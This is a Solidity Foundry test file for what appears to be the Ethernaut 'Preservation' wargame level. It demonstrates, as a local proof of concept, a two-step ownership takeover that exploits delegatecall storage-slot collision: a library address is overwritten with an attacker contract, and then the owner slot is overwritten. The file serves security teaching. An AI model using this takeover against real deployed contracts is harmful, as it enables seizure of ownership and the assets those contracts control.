// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {Preservation, LibraryContract} from "../src/16-Preservation.sol";
import {PreservationAttack} from "../src/attackers/PreservationAttack.sol";

contract PreservationTest is Test {
    Preservation public preservation;
    LibraryContract public lib1;
    LibraryContract public lib2;
    PreservationAttack public attackerContract;

    address public deployer = makeAddr("deployer");
    address public player = makeAddr("player");

    function setUp() public {
        vm.startPrank(deployer);
        lib1 = new LibraryContract();
        lib2 = new LibraryContract();
        preservation = new Preservation(address(lib1), address(lib2));
        vm.stopPrank();

        vm.prank(player);
        attackerContract = new PreservationAttack();
    }

    function test_InitialPreservationState() public view {
        assertEq(preservation.timeZone1Library(), address(lib1));
        assertEq(preservation.timeZone2Library(), address(lib2));
        assertEq(preservation.owner(), deployer);
    }

    function test_TwoStepDelegatecallOwnershipTakeover() public {
        vm.startPrank(player);

        // Step 1: Call setFirstTime with attackerContract address (as uint256).
        // LibraryContract.setTime writes to Slot 0, overwriting timeZone1Library!
        preservation.setFirstTime(uint256(uint160(address(attackerContract))));
        assertEq(
            preservation.timeZone1Library(),
            address(attackerContract),
            "Step 1 failed: timeZone1Library was not overwritten"
        );

        // Step 2: Call setFirstTime again with player address (as uint256).
        // Now Preservation delegatecalls PreservationAttack.setTime, which writes to Slot 2 (owner)!
        preservation.setFirstTime(uint256(uint160(player)));
        vm.stopPrank();

        assertEq(preservation.owner(), player, "Step 2 failed: owner was not overwritten");
        console2.log("Local PoC Success: timeZone1Library hijacked to:", preservation.timeZone1Library());
        console2.log("Local PoC Success: owner is now:", preservation.owner());
    }
}
